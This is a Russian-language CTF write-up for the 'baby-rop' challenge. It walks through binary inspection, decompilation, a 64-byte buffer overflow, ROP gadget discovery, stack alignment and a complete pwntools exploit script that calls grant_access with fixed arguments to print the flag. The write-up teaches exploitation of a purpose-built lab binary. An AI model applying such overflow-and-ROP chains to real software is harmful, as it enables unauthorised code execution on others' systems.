# baby-rop

## Описание

`files/baby-rop` — консоль «relay 8» с проверкой подписи. Она читает токен, затем печатает
`signature rejected`. Функция `grant_access` умеет отдавать флаг, но вызывает её только тот,
кто сможет передать ей три «правильных» аргумента.

Флаг на сервере лежит в `/app/flag.txt` рядом с бинарником.

## Решение

### Первичный осмотр файла

```
$ file files/baby-rop
files/baby-rop: ELF 64-bit LSB executable, x86-64, version 1 (SYSV),
dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0,
with debug_info, not stripped
```

```
$ readelf -h files/baby-rop
  Class:                             ELF64
  Data:                              2's complement, little endian
  Type:                              EXEC (Executable file)
  Machine:                           Advanced Micro Devices X86-64
  Entry point address:               0x4010b0
```

```
$ readelf -lW files/baby-rop | grep -E 'INTERP|GNU_STACK'
  INTERP         0x0000000000000394 0x0000000000400394 ... /lib64/ld-linux-x86-64.so.2
  GNU_STACK      0x0000000000000000 0x0000000000000000 ... RW     0x10
```

```
$ readelf -sW files/baby-rop | grep -E 'grant_access|read_token|helper_|main' | sort -k2
    13: 00000000004011b1   235 FUNC    LOCAL  DEFAULT   13 grant_access
    14: 000000000040129c    75 FUNC    LOCAL  DEFAULT   13 read_token
    44: 00000000004012e7    56 FUNC    GLOBAL DEFAULT   13 main
    22: 000000000040131f     2 FUNC    GLOBAL DEFAULT   13 helper_a
    38: 0000000000401321     2 FUNC    GLOBAL DEFAULT   13 helper_b
    23: 0000000000401323     2 FUNC    GLOBAL DEFAULT   13 helper_c
    39: 0000000000401325     1 FUNC    GLOBAL DEFAULT   13 helper_d
```

Что это даёт:

- `Type: EXEC`, адреса `0x40xxxx` — бинарник **non-PIE**, адреса фиксированы;
- `GNU_STACK ... RW` без `E` — **NX включён**;
- нет `__stack_chk_fail` — **канарейки нет**;
- **not stripped** — имена `grant_access`, `read_token` и вспомогательных `helper_*` видны сразу.

`checksec`:

```
$ checksec --file=files/baby-rop
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```

### Анализ в Ghidra

`read_token` содержит ту же ошибку, что и консоль из baby-pwn: в буфер на 64 байта читается
256 байт.

```c
void read_token(void)
{
    char token[64];

    puts("relay 8 // signature check");
    puts("token:");
    read(STDIN_FILENO, token, 256);   /* 256 байт в буфер на 64 */
    printf("token saved: %.64s\n", token);
}
```

`grant_access` в декомпиляторе:

```c
void grant_access(uint64_t key_a, uint64_t key_b, uint64_t key_c)
{
    char flag[128];
    int fd;
    ssize_t n;

    if (key_a != 0x1337)     { deny(); return; }
    if (key_b != 0xc0ffee)   { deny(); return; }
    if (key_c != 0xdeadbeef) { deny(); return; }

    fd = open("flag.txt", O_RDONLY);
    if (fd < 0) { write(1, "flag.txt is missing\n", 20); return; }
    n = read(fd, flag, sizeof(flag));
    if (n > 0) write(1, flag, (size_t)n);
    close(fd);
    _exit(0);
}
```

Ассемблер показывает, что аргументы действительно приходят в регистрах:

```
0x4011b1: push   rbp
0x4011b2: mov    rbp, rsp
0x4011b5: sub    rsp, 0xb0
0x4011bc: mov    [rbp - 0x98], rdi     ; key_a
0x4011c3: mov    [rbp - 0xa0], rsi     ; key_b
0x4011ca: mov    [rbp - 0xa8], rdx     ; key_c
0x4011d1: cmp    qword ptr [rbp - 0x98], 0x1337
...
```

То есть перед `grant_access` нужно просто положить `0x1337` в `rdi`, `0xc0ffee` в `rsi`
и `0xdeadbeef` в `rdx` — это первые три целочисленных аргумента по соглашению **SysV AMD64**.
Готовой функции, которая делает такой вызов, в бинарнике нет, поэтому собираем ROP-цепочку
из гаджетов, которые положил автор (`src/gadgets.S`).

### Поиск гаджетов: ROPgadget

```
$ ROPgadget --binary files/baby-rop --only 'pop|ret' | grep -E 'pop r(di|si|dx) ; ret'
0x000000000040131f : pop rdi ; ret
0x0000000000401321 : pop rsi ; ret
0x0000000000401323 : pop rdx ; ret
```

Это `helper_a`, `helper_b` и `helper_c` — по одному `pop` на каждый аргумент. Четвёртый
вспомогательный символ, `helper_d` (`0x401325`), — это просто `ret`; он нужен для
выравнивания стека и стоит первым элементом цепочки (см. раздел про выравнивание).

Тот же результат в pwntools:

```
$ python3 - <<'EOF'
from pwn import *
elf = ELF("files/baby-rop", checksec=False)
rop = ROP(elf)
for reg in ("rdi", "rsi", "rdx"):
    print(reg, hex(rop.find_gadget(["pop " + reg, "ret"]).address))
EOF
rdi 0x40131f
rsi 0x401321
rdx 0x401323
```

### Смещение до адреса возврата: 72

`read_token` компилируется так же, как `ask_name` в baby-pwn:

```
0x40129c: push   rbp
0x40129d: mov    rbp, rsp
0x4012a0: sub    rsp, 0x40        ; token[64]
0x4012b8: lea    rax, [rbp - 0x40]
0x4012bc: mov    edx, 0x100       ; 256 байт
0x4012c9: call   read
...
0x4012e5: leave
0x4012e6: ret
```

| адрес относительно `rbp` | содержимое |
|---|---|
| `rbp-0x40 .. rbp-0x01` | `char token[64]` |
| `rbp+0x00 .. rbp+0x07` | сохранённый `rbp` |
| `rbp+0x08 .. rbp+0x0f` | сохранённый адрес возврата (`RIP`) |

64 (буфер) + 8 (сохранённый `rbp`) = **72** — с этого смещения начинается цепочка.

### Раскладка цепочки

```
смещение  слово                                 назначение
--------  ------------------------------------  --------------------------------
72        0x401325  helper_d: ret                   выравнивание стека
80        0x40131f  helper_a: pop rdi; ret        -> rdi
88        0x0000000000001337                       key_a = 0x1337
96        0x401321  helper_b: pop rsi; ret        -> rsi
104       0x000000000000c0ffee                     key_b = 0xc0ffee
112       0x401323  helper_c: pop rdx; ret        -> rdx
120       0x0000000000deadbeef                     key_c = 0xdeadbeef
128       0x4011b1  grant_access                   печатает флаг, затем _exit(0)
```

Первые 72 байта — заполнитель. Каждый `pop X; ret` съедает два машинных слова: значение
для регистра и следующий адрес; поэтому пары идут строго `гаджет, значение`. Цепочка
заканчивается адресом `grant_access`; отдельное слово-заглушка не нужно, потому что функция
завершает процесс через `_exit(0)`.

### Выравнивание стека

Это тонкий момент, из-за которого цепочка иногда «падает» на `movaps` внутри libc.

- `read_token` возвращается по перезаписанному адресу; в этот момент `rsp` указывает на слово
  сразу за сохранённым `RIP` (смещение 80), и `rsp % 16 == 0`.
- SysV AMD64 требует, чтобы на входе в функцию (после `call`) было `rsp % 16 == 8`: тогда
  после `push rbp` стек выровнен на 16, и libc может безопасно использовать SSE.
- Поэтому первым элементом цепочки стоит `helper_d` — обычный `ret`. Он съедает 8 байт и
  делает `rsp % 16 == 8` на входе в `pop rdi; ret`.
- Три пары `pop X; ret` продвигают `rsp` на 16 байт каждая, поэтому выравнивание сохраняется
  и на входе в `grant_access` снова `rsp % 16 == 8` — ровно то, что ждёт ABI.

Без `helper_d` на входе в `grant_access` было бы `rsp % 16 == 0`; на этой задаче цепочка
всё равно работает, потому что функция использует только системные вызовы, но на другом
коде такая ошибка выравнивания приводит к падению на `movaps` внутри libc. Официальное
решение демонстрирует корректный вариант с `helper_d`.

### Эксплуатация (pwntools)


```python
from pwn import ELF, ROP, context, p64, remote

elf = ELF("files/baby-rop", checksec=False)
context.binary = elf
rop = ROP(elf)
rop.rdi = 0x1337
rop.rsi = 0xC0FFEE
rop.rdx = 0xDEADBEEF
rop.call(elf.symbols["grant_access"])
payload = b"A" * 72 + p64(elf.symbols["helper_d"]) + rop.chain()

context.log_level = "error"
io = remote(input("Host: "), int(input("Port: ")))
io.sendline(payload)
print(io.recvall(timeout=5).decode(errors="replace"))
```

`rop.rdi = ...` подставляет `pop rdi; ret` и значение, `rop.call(...)` — адрес `grant_access`.

Байты цепочки:

```
00000040  41 41 41 41 41 41 41 41  25 13 40 00 00 00 00 00
00000050  1f 13 40 00 00 00 00 00  37 13 00 00 00 00 00 00
00000060  21 13 40 00 00 00 00 00  ee ff c0 00 00 00 00 00
00000070  23 13 40 00 00 00 00 00  ef be ad de 00 00 00 00
00000080  b1 11 40 00 00 00 00 00
```

### Запуск

```
$ python3 solution/solve.py
SSL_CTF{c4ll1ngc0nv3nt10n}
```
